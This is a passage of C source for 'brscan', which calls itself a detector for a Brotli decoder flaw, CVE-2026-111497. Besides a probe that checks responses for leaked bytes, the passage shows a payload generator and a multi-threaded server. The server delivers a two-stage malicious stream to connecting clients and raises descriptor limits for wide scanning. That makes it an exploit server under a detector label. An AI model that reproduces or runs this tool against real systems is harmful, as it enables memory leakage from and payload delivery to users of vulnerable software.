    BrotliDecoderState *st = BrotliDecoderCreateInstance(NULL, NULL, NULL);
    uint8_t buf[65536];
    size_t total = 0;
    int err = 0;

    while (!err) {
        if (chunked) {
            if (read_line(&h, line, sizeof line) < 0) break;
            long size = strtol(line, NULL, 16);
            if (size <= 0) break;
            // by stated chunk length, not by socket read: a shortRead would
            // otherwise put the trailing CRLF into brotli data
            while (size > 0 && !err) {
                size_t take = (size_t)size < sizeof buf ? (size_t)size : sizeof buf;
                if (read_bytes(&h, buf, take)) {
                    err = -1;
                    break;
                }
                feed(st, buf, take, &total, &err);
                size -= (long)take;
            }
            read_line(&h, line, sizeof line);
        } else if (clen >= 0) {
            if (clen <= 0) break;
            size_t take = (size_t)clen < sizeof buf ? (size_t)clen : sizeof buf;
            if (read_bytes(&h, buf, take)) break;
            feed(st, buf, take, &total, &err);
            clen -= (long)take;
        } else {
            ssize_t n = available(&h);
            if (n <= 0) break;
            feed(st, h.buf + h.pos, (size_t)n, &total, &err);
            h.pos += (size_t)n;
        }
    }
    BrotliDecoderDestroyInstance(st);
    sigaction(SIGSEGV, &old, NULL);
    close(fd);

    printf("decoded %zu", total);
    if (err > 0) printf(", brotli code %d", err);
    printf("\n");
    if (err == BROTLI_DECODER_ERROR_FORMAT_BLOCK_SWITCH) {
        printf("=> patched, block switch rejected\n");
        return 1;
    }
    if (total > LEAK_MIN) {
        printf("=> vulnerable\n");
        return 0;
    }
    printf("=> not our stream\n");
    return 1;
}

static void usage(void) {
    fprintf(stderr,
        "brscan - CVE-2026-111497 detector\n\n"
        "  brscan gen <payload.bin>\n"
        "  brscan serve <payload.bin> [port] [workers] [stage1_len]\n"
        "  brscan probe <url>\n");
}

int main(int argc, char **argv) {
    if (argc < 2) {
        usage();
        return 2;
    }
    if (!strcmp(argv[1], "gen")) {
        if (argc < 3) {
            usage();
            return 2;
        }
        return make_payload(argv[2]);
    }
    if (!strcmp(argv[1], "probe")) {
        if (argc < 3) {
            usage();
            return 2;
        }
        return check_url(argv[2]);
    }

    int at = strcmp(argv[1], "serve") ? 1 : 2;
    if (argc <= at) {
        usage();
        return 2;
    }
    payload_path = argv[at];
    int port = argc > at + 1 ? atoi(argv[at + 1]) : 8088;
    int nworkers = argc > at + 2 ? atoi(argv[at + 2]) : (int)sysconf(_SC_NPROCESSORS_ONLN);
    if (nworkers < 1) nworkers = 1;

    // a wide scan needs more than the default 1024 descriptors
    struct rlimit rl;
    if (!getrlimit(RLIMIT_NOFILE, &rl)) {
        rl.rlim_cur = rl.rlim_max;
        setrlimit(RLIMIT_NOFILE, &rl);
    }

    payload_fd = open(payload_path, O_RDONLY);
    if (payload_fd < 0) {
        perror(payload_path);
        return 1;
    }
    struct stat st;
    if (fstat(payload_fd, &st) || !S_ISREG(st.st_mode)) {
        fprintf(stderr, "%s is not a regular file\n", payload_path);
        return 1;
    }
    payload_len = st.st_size;
    // the three alignment bytes belong to stage1, stage2 is all that follows
    stage1_len = payload_len - (off_t)sizeof STAGE2;
    if (argc > at + 3) stage1_len = atoll(argv[at + 3]);
    if (stage1_len <= 0 || stage1_len >= payload_len) {
        fprintf(stderr, "payload too short or bad stage1 boundary\n");
        return 1;
    }
    if (posix_fadvise(payload_fd, 0, payload_len, POSIX_FADV_WILLNEED))
        logf_("cache warmup skipped\n");

    signal(SIGPIPE, SIG_IGN);
    seentab = calloc(1 << 16, sizeof *seentab);
    seenmask = (1 << 16) - 1;

    logf_("brscan :%d, workers %d, payload %lld bytes, stage1 %lld\n",
          port, nworkers, (long long)payload_len, (long long)stage1_len);
    for (int i = 0; i < nworkers; i++) {
        pthread_t th;
        struct worker_arg *wa = malloc(sizeof *wa);
        wa->port = port;
        wa->id = i;
        if (pthread_create(&th, NULL, serve_loop, wa)) {
            perror("pthread_create");
            return 1;
        }
        pthread_detach(th);
    }
    for (;;) pause();
}
